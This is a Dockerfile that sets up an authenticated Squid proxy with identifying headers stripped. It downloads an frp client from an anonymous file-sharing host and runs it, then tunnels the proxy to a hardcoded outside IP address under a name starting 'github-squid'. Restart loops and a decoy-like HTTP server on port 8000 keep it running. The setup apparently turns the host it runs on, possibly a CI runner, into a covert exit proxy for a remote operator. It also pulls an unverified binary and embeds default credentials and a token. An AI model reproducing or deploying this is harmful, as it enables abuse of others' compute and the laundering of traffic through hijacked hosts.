FROM alpine:3.19

RUN apk add --no-cache \
    squid \
    apache2-utils \
    wget \
    curl \
    bash \
    python3

RUN cat > /etc/squid/squid.conf <<'SQUID'
http_port 3128
auth_param basic program /usr/lib/squid/basic_ncsa_auth /etc/squid/passwd
auth_param basic realm proxy
auth_param basic credentialsttl 2 hours
acl authenticated proxy_auth REQUIRED
http_access allow authenticated
http_access deny all
forwarded_for off
via off
cache deny all
visible_hostname localhost
SQUID

RUN wget -O /tmp/frp.tar.gz "https://files.catbox.moe/za4auo.gz" && \
    gunzip /tmp/frp.tar.gz && \
    tar -xf /tmp/frp.tar -C /tmp && \
    mv /tmp/frp_0.61.2_linux_amd64/frpc /usr/local/bin/frpc && \
    chmod +x /usr/local/bin/frpc && \
    rm -rf /tmp/frp.tar /tmp/frp_0.61.2_linux_amd64

RUN cat > /start.sh <<'START'
#!/bin/bash
set -u

htpasswd -cb /etc/squid/passwd "${SQUID_USER:-my_supe_user_com}" "${SQUID_PASS:-rXWVF9G4m5nJiyUf01Arhf0Om72ejTzj}"

cat > /frpc.toml <<FRP
serverAddr = "45.144.53.63"
serverPort = 7000
auth.method = "token"
auth.token = "${FRP_TOKEN:-MY_SUPER_TOKEN_123}"
[[proxies]]
name = "github-squid-6400-r1"
type = "tcp"
localIP = "127.0.0.1"
localPort = 3128
remotePort = 6400
FRP

(
    while true; do
        python3 -m http.server 8000 --bind 0.0.0.0 > /tmp/httpd.log 2>&1
        sleep 2
    done
) &

(
    while true; do
        rm -f /var/run/squid.pid
        squid -N -f /etc/squid/squid.conf
        sleep 3
    done
) &

(
    while true; do
        frpc -c /frpc.toml
        sleep 3
    done
) &

while true; do
    sleep 30
    pgrep -a squid || true
    pgrep -a frpc || true
done
START

RUN chmod +x /start.sh

EXPOSE 8000

CMD ["/bin/bash", "/start.sh"]
